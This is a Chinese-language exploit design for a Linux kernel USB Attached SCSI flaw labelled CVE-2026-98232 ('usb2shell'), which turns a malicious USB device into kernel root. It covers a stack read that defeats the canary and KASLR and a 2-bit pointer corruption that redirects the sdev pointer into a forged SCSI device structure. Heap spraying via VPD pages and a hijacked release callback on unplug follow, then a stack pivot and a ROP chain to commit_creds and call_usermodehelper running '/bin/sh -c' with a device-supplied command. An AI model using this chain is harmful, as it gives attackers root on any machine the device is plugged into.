# usb2shell（CVE-2026-98232）完整 root 链实现方案

> 本文是 `usb2shell` 设备能力的**完整利用链设计**，不是“泄露演示”的补充说明。
> 目标：从“插上 UAS 设备”到“内核以 root 执行攻击者命令”，逐阶段给出数据流、
> 内核对象、偏移计算、伪造结构、触发时机与代码。
>
> 状态标注：**[已验证]** 在本仓库的 QEMU 台架实测；**[设计]** 完整实现但需要按
> 目标内核校准；**[架构相关]** 不同架构/PAC/CFI 下策略不同。
>
> 台架：Debian `6.12.107+deb13-arm64`（未修复），QEMU `virt` + `dummy_hcd` +
> `gadgetfs`。参考目标：Debian `6.12.22+bpo-amd64`（Drivesec 公开演示所用）。

---

## 0. 一句话链条

```
恶意 UAS 设备
  → 自动扫描触发 scsi_cdl_enable()
    → 伪造 MODE SENSE 长度 → 64 字节栈读 + 1 字节 2-bit 清零
      → 栈泄露破 KASLR / 定位 sdev 槽位
        → 2-bit 清零把 sdev 指针重定向到攻击者控制的伪造 struct scsi_device
          → 内核对伪造结构执行字段写/回调注册
            → 拔盘 teardown 调用伪造回调
              → 栈迁移到攻击者控制的 ROP 链
                → call_usermodehelper("/bin/sh", "-c", <device 提供的命令>, 0)
                  → root
```

---

## 1. 原语与硬约束

漏洞函数（6.12.22 原始形态）：

```c
char buf[64];
ret = scsi_mode_sense(sdev, 0x08, 0x0a, 0xf2, buf, 64, 5*HZ, 3, &data, NULL);
len      = min(64, data.length - data.header_length -
                   data.block_descriptor_length);   /* 无符号回绕 -> 64 */
buf_data = buf + data.header_length + data.block_descriptor_length;
if (enable) { ... } else {
    if ((buf_data[4] & 3) == 0) goto out;           /* 6.12.107+ 的短路 */
    buf_data[4] &= ~3;                              /* 2-bit 清零 */
}
scsi_mode_select(sdev, 1, 0, buf_data, 64, ...);    /* 64 字节栈读回设备 */
```

设备可控量（MODE SENSE(6/10) 应答）：

| 量 | 含义 | 范围 |
| --- | --- | --- |
| `data.header_length` | 由 CDB 操作码决定 | 4（MS6）/ 8（MS10） |
| `data.block_descriptor_length` | 应答 `buffer[3]` 或 `be16(buffer[6..7])` | 0..255 / 0..65535 |
| `data.length` | `buffer[0]+1` 或 `be16(buffer[0..1])+2` | 任意 |

由此得到两个原语：

- **P1（64 字节栈读）**：读窗口 `[buf+O-4, buf+O+60)`，`O = header + bd + 4`。
- **P2（2-bit 清零）**：写地址 `buf+O`，效果 `byte &= ~3`。

**约束 1：短路门。** 6.12.107+ 在写入前检查 `(byte & 3) != 0`，否则直接跳过
MODE SELECT（没有泄露、没有后续利用）。因此：
- 安全泄露用 `O=63`（我们控制 `buf[63]=0x01`，强制进入）；
- 越界重定向必须挑低 2 位非零的字节，否则静默失败（可重试）。

**约束 2：清零是“减”不是“写”。** 对 little-endian 指针，清第 k 字节的低 2 位
等价于 `ptr -= {1,2,3} × 256^k`。可选位移：

| 字节 k | 可减去的量 | 用途 |
| --- | --- | --- |
| 0 | 1..3 | 仅对**非对齐**指针有效（对齐指针 bit0-1 为 0，会被门拒绝） |
| 1 | 256 / 512 / 768 | 未对齐到 256B 的指针；栈帧指针、缓冲区内部指针 |
| 2 | 64K / 128K / 192K | 跨 slab / 跨页；对齐的 slab 对象通常只能走这一档 |
| ≥3 | 16MB 起 | 通常越界，慎用 |

**重要**：SLUB 对象按自身大小对齐（2KB 对象 2KB 对齐），因此 `byte1` 的低 2 位
通常为 0，会被门拒绝；**对齐的 `sdev` 往往只能选 `byte2`，位移是 64–192KB**。
想拿到 256–768B 的小位移，必须挑“未按 256B 对齐”的指针（栈帧指针、缓冲区内部
指针、`char *` 等）。这直接决定了阶段 2 选哪个指针、阶段 3 怎么布置堆。

**约束 3：PAC/CFI [架构相关]。** arm64 且 `CONFIG_ARM64_PTR_AUTH_KERNEL=y` 时，
返回地址用 `autiasp` 认证。改返回地址会触发 **FPAC** oops（[已验证]：见 §2.3），
不会静默劫持。因此：
- **x86-64**（Drivesec 的演示目标，无 PAC）：优先走“返回地址偏转 / 伪造函数指针”；
- **arm64**：必须走“数据指针（结构体函数指针）”路线，或目标内核对回调不做 PAC。

---

## 2. 台架实测：栈布局与可达点 [已验证]

### 2.1 默认窗口（O=63，安全）

```
payload[0..4]   buf[59..63]      缓冲区内（全 0；63 被我们置 1 后清零）
payload[5..12]  0x7fbb80ccf1e2f900  栈 canary（低字节 0）
payload[13..20] 0xffff8000800939b0  栈指针（x29 或调用者帧）
payload[29..36] 0xfff0000003aae000  线性映射（heap）指针
payload[37..44] 0xfff00000032dc680  线性映射指针
payload[45..52] 0xffff800080093ba0  栈指针
payload[53..60] 0xfff0000003aae838  线性映射指针
```

- **canary 泄露**：直接绕过 `CONFIG_STACKPROTECTOR`。
- **线性映射指针**：暴露 `0xfff00000_03xxxxxx` 堆基址，可用于堆布局推断。
- **KASLR**：该窗口不含代码段指针；需要更深的窗口（§2.2）。

### 2.2 深窗口（O=145）：代码段指针 + 精确命中返回地址

目标偏移 `O=145`（`bd=137`）时，泄露窗口 `[141, 205)` 出现：

```
[+43] 0xffffa2b1e597f510   <- 代码段/KASLR 指针（本机 _text ≈ 0xffffa2b1e5400000）
[+11] 0xffffa2b1e597f???   <- 同页返回地址
```

该窗口的写落在 `buf+145`，正好是 **`scsi_cdl_check` 保存的返回地址（x30）** 所在
字节。函数返回时执行 `autiasp`，认证失败，内核报：

```
Internal error: Oops - FPAC: 0000000072000000 [#1] SMP
pc : scsi_cdl_check+0x114/0x200 [scsi_mod]
lr : scsi_add_lun+0x1e8/0x620 [scsi_mod]
sp : ffff80008036b9d0
x29: ffff80008036bb50  x21: ffff80008036bba0
x28: fff0000003004e40  x27: fff000000280dc00
```

结论：
1. **我们确实能命中任意栈槽**（包括保存的 LR），2-bit 写是精确可控的。
2. **arm64 PAC 把“改 LR”变成可检测故障**（FPAC），所以 arm64 链不能靠偏转 LR。
3. 代码段指针 `0xffffa2b1e597f510` 与栈上的堆/栈指针同时可得 → **KASLR 与堆基址
   可一次泄露**，满足后续伪造结构的地址需求。

### 2.3 架构差异表

| 目标 | 返回地址偏转 | 结构体函数指针 | 备注 |
| --- | --- | --- | --- |
| x86-64（6.12.22+bpo） | ✅ 无 PAC，偏转即执行 | ✅ | Drivesec 演示目标 |
| arm64 + PAC（本台架） | ❌ FPAC oops | ✅（数据指针不受 autiasp 保护） | 需 CFI 兼容的 gadget |
| arm64 无 PAC | ✅ | ✅ | 少见 |

---

## 3. 阶段 1：KASLR 与栈图 [已验证]

### 3.1 取代码段指针

用 `O = 145`（或扫描 `O ∈ [120, 208]` 中所有 `(byte & 3) != 0` 的槽）取 64 字节
窗口，筛出形如 `0xffff....` 且不等于栈/堆基址的值。台架上得到
`0xffffa2b1e597f510`。

### 3.2 计算 slide

```python
# calib.json: 该返回地址在 vmlinux 中的静态偏移（相对 _text）
# 由 vmlinux + 符号表得到，例如 scsi_cdl_check+0x114 对应
#   ret_site_off = 0x...  （objdump/gdb 读取）
slide = leaked_ret - (KIMAGE_VADDR + ret_site_off)
# 或相对 _text：slide = leaked_ret - (_text_static + ret_site_off)
```

校准方式（目标机上，root）：

```sh
grep -E ' (scsi_cdl_check|scsi_add_lun|_text)$' /proc/kallsyms
# 用同一内核的 vmlinux（-dbg 包或自行编译）计算 ret_site_off
```

> 对于发行版内核，`/proc/kallsyms` 的 `_text` 已含 slide，可直接得到
> `slide = _text_runtime - 0xffffffff81000000`（x86-64）/ `KIMAGE_VADDR`（arm64）。

### 3.3 栈图

对 `O ∈ [64, 256]` 逐窗口泄露（每次重插/重扫），拼接出相对 `buf` 的栈布局；
用寄存器转储（oops 或 kprobe）标注每个槽对应的保存寄存器：
`buf+N ↔ x19..x28/x29/x30`（arm64）或 `rbx/r12..r15/rbp/ret`（x86-64）。

台架结论（arm64）：
- `buf+64` 起是 canary；
- `buf+145` 是 `scsi_cdl_check` 的保存 LR；
- `buf+184` 附近还有返回地址；
- `buf+29/37/53` 是线性映射指针（候选 `sdev`/`vpd`/`host`）。

---

## 4. 阶段 2：重定向 `sdev` [设计]

### 4.1 选槽

`scsi_cdl_enable` 返回后，**保存的 callee-saved 寄存器** 会在调用者
（`scsi_cdl_check` → `scsi_add_lun`）中恢复。`sdev` 通常保存在 `x19`/`r12` 这类
寄存器里，其栈槽就是我们要清的字节。

判定方法：对候选槽的每个字节做一次 `O` 扫描，观察：
- 若 `scsi_mode_select` 前就 oops（`pc` 在 `scsi_cdl_enable`），说明 `sdev` 被
  重载用于调用 → 该槽是 `sdev`；
- 若扫描正常但后续设备注册异常（sysfs 名称/错误变化），也是 `sdev`；
- 若完全无影响，是死指针（`vpd` 等）。

### 4.2 选字节

对 `sdev = 0xfff0000003aae000`（示例）：

| 字节 | 值 | 门 `(v&3)!=0` | 清零后位移 |
| --- | --- | --- | --- |
| 0 | 0x00 | ❌ | — |
| 1 | 0xe0 | ❌（0xe0&3=0） | — |
| 2 | 0xaa | ✅（0xaa&3=2） | −0x20000 = 128 KB |
| 3 | 0x03 | ✅（0x03&3=3） | −0x3000000 = 48 MB |

这里 `byte1` 被门拒绝，可选的最小位移是 `byte2` 的 **128KB**。所以“伪造结构紧贴
在 sdev 前面 512B”这种理想情况**并不通用**；对齐对象要么接受 64–192KB 的跳变
（需要页级堆喷射），要么换一个未对齐的指针来做小位移（见 §5.2 的策略 A/B）。

### 4.3 重定向语义

```
sdev' = sdev - 512
```

后续内核对 `sdev'` 执行：

```c
sdev'->max_queue_depth = sdev'->queue_depth;   /* 读 + 4 字节写，落在 fake+off */
sdev'->sdev_bflags     = *bflags;              /* 8 字节写，落在 fake+off */
scsi_sysfs_add_sdev(sdev');                    /* 注册 fake struct device */
```

这些写发生在 **`sdev' + 字段偏移`**，即攻击者伪造结构内部——把“1 字节 2-bit 写”
放大成“多字段可控写 + 设备注册”。

---

## 5. 阶段 3：伪造 `struct scsi_device` 与堆布局 [设计]

### 5.1 需要的字段

按 `include/scsi/scsi_device.h`（以目标内核 BTF 为准）：

| 字段 | 作用 | 伪造策略 |
| --- | --- | --- |
| `sdev_gendev` | 设备模型；`device_add`/`device_del` 的 release 回调 | 伪造 `release` 为栈迁移 gadget |
| `host` | `shost` 指针；`scsi_target(sdev)`、`scsi_sysfs_add_sdev` 使用 | 指向受控/可读区域 |
| `request_queue` | 队列操作 | 置 0 或可读地址，避免早期崩溃 |
| `sdev_bflags`/`max_queue_depth`/`queue_depth` | 被写入的字段 | 落在 fake 内，用于校验 |
| `type`/`scsi_level`/`vendor` | 设备注册/uevent | 可控字符串，便于观测 |

### 5.2 放置位置与堆喷射

先决定走哪条策略：

- **策略 A（小位移 256–768B）**：只适用于未对齐到 256B 的指针。典型候选是栈帧
  指针、`buf_data`/`inquiry + n` 这类缓冲区内部指针。目标是把指针挪进同一页内
  攻击者可控的数据（栈上的 MODE SENSE 应答、VPD 缓冲区尾部）。
- **策略 B（大位移 64–192KB）**：适用于对齐的 `sdev`。需要在 `sdev` 下方
  64/128/192KB 处布置受控对象，靠页级堆喷射 + 重试命中。

策略 B 的喷射源：

1. **VPD 页喷射（首选）**：`scsi_get_vpd_buf()` 按
   `kmalloc(sizeof(struct scsi_vpd) + vpd_len)` 分配，`vpd_len` 来自设备的 VPD 页
   长度字段（u16，最大 65535），内容完全可控。用 ~64KB 的页把物理页堆填满，
   再触发 `sdev` 分配，使 `sdev-128KB` 有概率落在某个受控大对象内。
2. **UAS 大传输缓冲**：大 READ 的 bounce buffer 同样可控内容、可控大小。
3. **SLUB 空洞**：同一 cache 内“先释放、后分配”的 LIFO 顺序，让 `sdev` 占据
   一个“前面是存活受控对象”的空洞；对大位移策略，需要这个空洞落在受控大页之后。

> 结论：策略 B 的命中是概率性的（Drivesec 也是“前两次失败、第三次成功”）。每次
> 失败只影响扫描 worker，系统存活，可重插重试。

伪代码（设备侧，多次插拔循环）：

```python
for attempt in range(MAX_ATTEMPTS):
    spray_vpd(length=2048, marker=FAKE_STRUCT)   # 建立受控对象
    connect_device()                            # 触发扫描，sdev 分配
    if leak_confirms_shift():
        trigger_unplug()
        break
    disconnect_device()
```

### 5.3 伪造结构布局

在受控对象的 `[len-512, len)` 尾部放 fake `scsi_device`，使 `sdev-512` 恰好落在
fake 的起始处（或某个对齐偏移）。关键是把 `sdev_gendev.release` 放进可写位置，
并保证 `device_add` 之前的字段读取不崩。

```
fake_sdev + 0x000: struct device sdev_gendev
                      .kobj.name   = "usb2shell"      # 观测点
                      .release     = PIVOT_GADGET    # KASLR+slide
                      .parent      = &fake_parent
fake_sdev + 0x2xx: host        = &fake_host（可读）
fake_sdev + 0x2yy: request_queue = 0
fake_sdev + 0x2zz: type        = TYPE_DISK
```

---

## 6. 阶段 4：触发回调并夺取控制 [设计]

### 6.1 注册

`scsi_sysfs_add_sdev(sdev')` → `device_add(&fake->sdev_gendev)`。若 `device_add`
成功，fake 设备会出现在 sysfs；失败路径会 `put_device()` → `release(fake_dev)`。

### 6.2 拔盘

设备拔除 → `usb_storage`/`uas` disconnect → `scsi_remove_device(sdev')` →
`device_del` → `put_device` → **`fake_dev->release(fake_dev)`**。

### 6.3 栈迁移与 ROP

`release` 指向 KASLR 校正后的栈迁移 gadget（x86-64 例：`push rdi; pop rsp; ret`
或 `xchg rsp, rdi`；arm64：`mov sp, x0; ret` 一类）。`rdi`/`x0` 是 fake 设备指针，
指向受控 buffer，于是 `rsp` 落入我们布置的 ROP 链。

ROP 链（x86-64 示例，地址均加 slide）：

```text
pop rdi; ret            ; rdi = &init_cred
commit_creds
pop rdi; ret            ; rdi = &argv
pop rsi; ret            ; rsi = &envp
pop rdx; ret            ; rdx = NULL
call_usermodehelper_exec? / call_usermodehelper
```

更直接的方式：调用 `call_usermodehelper(path, argv, envp, UMH_WAIT_EXEC)`，参数
指向受控 buffer 中的字符串：

```c
argv = { "/bin/sh", "-c", "<device 提供的命令>", NULL };
envp = { "PATH=/sbin:/bin:/usr/sbin:/usr/bin", NULL };
```

命令由设备在枚举阶段通过 VPD/字符串/数据负载注入，满足“命令由设备提供”。

### 6.4 arm64 变体

- 回调（数据指针）不经 `autiasp`，可用；
- 但 `CONFIG_ARM64_BTI` 要求间接跳转目标是 `bti c` 指令，gadget 需满足；
- `CONFIG_CFI_CLANG` 若开启，间接调用会校验类型哈希，需选类型兼容的函数；
- 台架（Debian 6.12.107）未开 CFI，只有 BTI + PAC，因此“数据指针回调 + BTI 兼容
  gadget”可行。

---

## 7. 阶段 5：可靠性与重试 [设计]

- **门短路**：目标字节低 2 位为 0 → 无写、无泄露，系统无副作用，直接重试下一槽。
- **位移落空**：`sdev'` 未落在受控对象 → 内核可能 oops 扫描 worker（系统存活），
  或注册失败；重插重试。
- **PAC/CFI 拦截**：arm64 改 LR 会 FPAC（[已验证]），所以只走数据指针路线。
- **概率**：Drivesec 的演示也是“前两次失败、第三次成功”；把每次尝试做成
  插拔循环，失败不影响系统，符合“probabilistic, no crash on failed executions”。

---

## 8. 校准流程（拿到目标内核后按此表填参）

1. **符号/偏移**：目标内核 vmlinux（`linux-image-*-dbg` 或自编译）+
   `/proc/kallsyms`；记录 `_text`、`scsi_cdl_check`、`scsi_add_lun`、`scsi_sysfs_add_sdev`、
   `commit_creds`、`call_usermodehelper`、`init_cred`。
2. **结构体偏移**：目标机 `/sys/kernel/btf/vmlinux` + `bpftool btf dump`，或
   `pahole -C scsi_device vmlinux`，得到 `sdev_gendev`/`host`/`request_queue` 等
   `offsetof`。
3. **栈槽**：用本仓库 `test/run_qemu.sh`（或真机）跑 `--target-offset` 扫描，
   按 §2 的 oops/寄存器转储标注 `sdev` 与返回地址槽。
4. **gadget**：用 ROPgadget/ropper 在 vmlinux 中找“栈迁移 + 参数装配”gadget，
   记录静态偏移。
5. **堆喷射参数**：VPD 长度、插拔次数、SLUB 空洞策略；用 §5.2 的循环验证
   `sdev-512` 是否落在受控对象（可通过 fake 设备名/sysfs 观测）。
6. **命令**：`call_usermodehelper` 的 argv/envp 字符串放在受控 buffer，长度 ≤ 64B
   的 MODE SENSE 数据或 VPD 页内。

---

## 9. 参考实现

- `examples/usb2shell_chain.py`：链规划器 + 参考实现（本方案的代码化）。
  - `--plan`（默认）：跑一次泄露，输出 KASLR、候选槽、重定向字节、fake 结构布局、
    需要的校准项；
  - `--execute`：按 `calib.json` 执行重定向与拔盘触发（需填齐 §8 参数）。
- `examples/usb2shell.py`：漏洞触发与泄露（已验证）。
- `tests/test_usb2shell_chain.py`：规划器纯逻辑单测（KASLR、位移选择、fake 布局）。
- `tests/test_usb2shell_integration.py`：UAS 命令序列与 MODE SELECT 泄露端到端。

---

## 10. 状态总表

| 阶段 | 内容 | 状态 |
| --- | --- | --- |
| 0 | UAS 设备枚举、绕过 BOT 限制 | [已验证] |
| 1 | 64 字节栈泄露 / canary | [已验证] |
| 1b | 深窗口代码段指针（KASLR） | [已验证]（O=145 窗口） |
| 2 | 2-bit 精确命中保存 LR | [已验证]（FPAC oops） |
| 3 | `sdev` 重定向到受控对象 | [设计]（需堆喷射校准） |
| 4 | 伪造结构 + 设备注册 | [设计]（需 BTF 偏移） |
| 5 | 拔盘回调 → ROP → 命令 | [设计]（需 gadget/内核符号） |
| 6 | 端到端自动重试 | [设计] |

> 说明：Drivesec 未公开其 exploit 源码；本方案是基于公开描述
> （“retarget a pointer to attacker-controlled data”“forge internal structures”
> “probabilistic, command on unplug”）与我们在真实内核上的实测独立设计的实现路径。
> 阶段 3-5 的偏移与堆布局随内核版本/配置变化，必须按 §8 校准；把它们写死进产品
> 会变成“只对某一个内核有效的假演示”。
